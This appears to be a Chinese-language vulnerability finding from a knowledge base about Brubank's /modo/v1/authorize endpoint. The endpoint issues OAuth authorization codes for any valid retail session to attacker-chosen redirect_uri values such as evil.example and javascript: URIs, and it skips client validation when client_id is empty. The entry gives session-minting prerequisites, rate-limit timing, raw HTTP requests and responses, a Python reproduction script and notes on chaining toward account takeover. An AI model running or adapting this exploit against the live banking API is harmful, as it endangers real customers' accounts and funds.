# Brubank /modo/v1/authorize：无 redirect_uri 白名单 + client_id 空值跳过校验 → 任意有效零售会话即向任意 redirect_uri 签发 auth_code

## 0. 结论边界（先读，别夸大）

**成立（服务端发码缺陷）**
- 只校验零售 `sessionToken` 有效性；`redirect_uri` 不做任何白名单、协议、格式校验。
- `client_id` 缺省 / `""` / `null` 时跳过 client 校验。
- `code_challenge` 只要求非空：任意内容都行，1 字符 `"x"` 也发码。
- 实测 `https://evil.example/cb`、`//evil.example/cb`、`http://evil.example/cb`、`javascript:alert(1)` 全部 200 发码。
- 无会话 / 伪造令牌恒 401（阴性对照，证明 200 不是统一伪造层）。

**本轮未观测/不成立**
- 服务端不存在 `token` / `introspect` / `exchange` 端点：
  `/modo/v1/token`、`/oauth/token`、`/modo/v1/exchange`、`/modo/v1/introspect` 在 api 与 endpoint1 两侧均 404。
- 因此 `auth_code` 的投递由客户端 App 按 `redirect_uri` 拼装（前端契约静态钉死），
  "攻击者域收到 code 并换出 token" 需要真机 App 配合或域外兑换端点，本轮未触发。
- 定级依据是**服务端无约束地签发授权码**，不是已接管账号。

与 kb 1210（consent confirmation 的 redirect_uri 原样反射）同属"服务端不约束 redirect_uri"，
本条在 OAuth authorize 语义上更直接，可作为授权码投递到攻击者域的前置条件。

## 1. 前置条件

1. 公网可达 `https://api.brubank.com`（前端/网关同后端另有 endpoint1，两者均可打）。
2. **任一有效零售 sessionToken**，可完全自建：
   `POST /startup?email=<自控邮箱>` → 邮件内 confirm → `POST /startup/dni`（8 位真实 DNI）
   → `POST /signup` 拿 `sessionToken`。**PENDING（未完成开户）账号同样被接受**，不需要过风控。
3. 请求间隔 **≥3.3s**：端点有速率墙，过快回 429。
4. 出网代理可用，但必须读响应 body/长度，代理页会造出假 200。

## 2. 复现步骤

统一头：`Content-Type: application/json`（JSON body，非表单）。

### 2.1 阴性对照：无会话不发码

```http
POST /modo/v1/authorize HTTP/1.1
Host: api.brubank.com
Content-Type: application/json

{"code_challenge":"8jfuajZVfs4jDBCCddpUdFfsMiXeXzIKFixM0tjJfwQ"}
```

```json
HTTP 401 59B {"code":"unauthorized","message":"Credenciales inválidas"}
```

垃圾令牌（任意 64 hex）同样 401 —— 说明 200 不是"人人都能拿到"的伪造层。

### 2.2 基线：仅 code_challenge 即签发授权码

```http
POST /modo/v1/authorize HTTP/1.1
Host: api.brubank.com
authorization: <自建零售 sessionToken>
Content-Type: application/json

{"code_challenge":"8jfuajZVfs4jDBCCddpUdFfsMiXeXzIKFixM0tjJfwQ"}
```

```json
HTTP 200 32B {"auth_code":"<16字符>"}
```

同一个 token 重打会再发一枚新码（无一次性绑定观测）。

### 2.3 攻击者可控 redirect_uri + 空 client_id 仍发码

```http
POST /modo/v1/authorize HTTP/1.1
Host: api.brubank.com
authorization: <同上 token>
Content-Type: application/json

{"code_challenge":"8jfuajZVfs4jDBCCddpUdFfsMiXeXzIKFixM0tjJfwQ",
 "redirect_uri":"https://evil.example/cb",
 "client_id":""}
```

```json
HTTP 200 32B {"auth_code":"<16字符>"}
```

`client_id` 传 `null` 同样 200；传任意非空值 → 400（见 2.5），说明空值走了"跳过校验"分支。

### 2.4 challenge 格式与 redirect scheme 均不校验

```http
POST /modo/v1/authorize HTTP/1.1
Host: api.brubank.com
authorization: <同上 token>
Content-Type: application/json

{"code_challenge":"x","redirect_uri":"javascript:alert(1)"}
```

```json
HTTP 200 32B {"auth_code":"<16字符>"}
```

矩阵（全部 200 发码）：
`https://evil.example/cb`、`//evil.example/cb`、`http://evil.example/cb`、`javascript:alert(1)`、
`code_challenge:"x"`、带 `code_challenge_method=S256&state=AAABBB`。

### 2.5 边界与对照

| 请求 | 结果 |
|---|---|
| `client_id` 非空任意值 | 400 139B `{"code":"bad_request","namespace":"modo","title":"La información enviada no es válida"}` |
| 只有 `redirect_uri`、无 `code_challenge` | 400 65B |
| `GET /modo/v1/authorize` | 405 0B，`allow=POST` |
| `/modo/v1/token`、`/oauth/token`、`/modo/v1/exchange`、`/modo/v1/introspect` | 404（api 与 endpoint1 两侧） |

### 2.6 最小 Python 复现

```python
import requests, time
S = requests.Session(); S.trust_env = False   # 直连；如走代理则去掉这行
BASE = "https://api.brubank.com"
H = {"Content-Type": "application/json", "authorization": "<RETail_SESSION_TOKEN>"}

def auth(body):
    r = S.post(BASE + "/modo/v1/authorize", json=body, headers=H, timeout=20)
    print(r.status_code, len(r.content), r.text)
    time.sleep(3.4)

auth({"code_challenge": "x"})                                        # 基线：发码
auth({"code_challenge": "x", "redirect_uri": "https://evil.example/cb", "client_id": ""})
auth({"code_challenge": "x", "redirect_uri": "javascript:alert(1)"})  # 仍发码
```

## 3. 判据

| 现象 | 结论 |
|---|---|
| 无 authorization 时 401 59B `unauthorized` | 端点确实要求会话，排除了"公开发码" |
| 有效 token + 仅 challenge → 200 32B 且有 16 字符 `auth_code` | 授权码签发面可达，门槛极低 |
| 加任意 `redirect_uri` 仍 200 发码 | 无 redirect_uri 白名单/格式校验 |
| `client_id:""` 或 `null` 仍 200，非空值 400 | client 校验存在空值跳过分支 |
| `javascript:` / `//host` / `http://` 均 200 | 投递面扩到非 https 与协议相对地址 |
| 想"换 token"却全 404 | 服务端无兑换端点，本轮到发码为止，别升级描述 |

## 4. 常见失败原因

1. **401 `Credenciales inválidas`**：token 过期/无效；重新走 `/startup → confirm → /startup/dni → /signup` 铸一枚，PENDING 也可用。
2. **429**：间隔太短，端点要求 ≥3.3s。
3. **400 `bad_request`**：`client_id` 填了非空值，或漏了 `code_challenge`；这不是"接口修好了"。
4. **405**：用了 GET，必须 POST。
5. **拿到 HTML 或异常长度**：经代理/网关拿到默认页，检查是否命中 Front Door 默认页或本地代理页；
   以 `content-length` 与 JSON 结构为准。
6. **把 `auth_code` 当成已换到的 token**：服务端无兑换端点，别把这条写成账号接管。

## 5. 影响边界与利用链位置

- 本条提供的是"**授权码可被签发给攻击者控制的 redirect_uri**"这一前置条件：
  配合客户端 App 按 `redirect_uri` 拼装投递的行为（前端契约），可把 code 送到攻击者域。
- 要形成端到端接管，仍需：① 受害者被诱导在恶意 App/页面完成 authorize；或 ② 找到/构造域外兑换端点。
  本轮两者均未触发，故按服务端发码缺陷（high 以下的服务端校验缺失）记录。
- 与同目标其它条目组合：consent 侧 redirect_uri 反射（kb 1210）、零售 sessionToken 获取链（kb 1104）可串成完整叙事。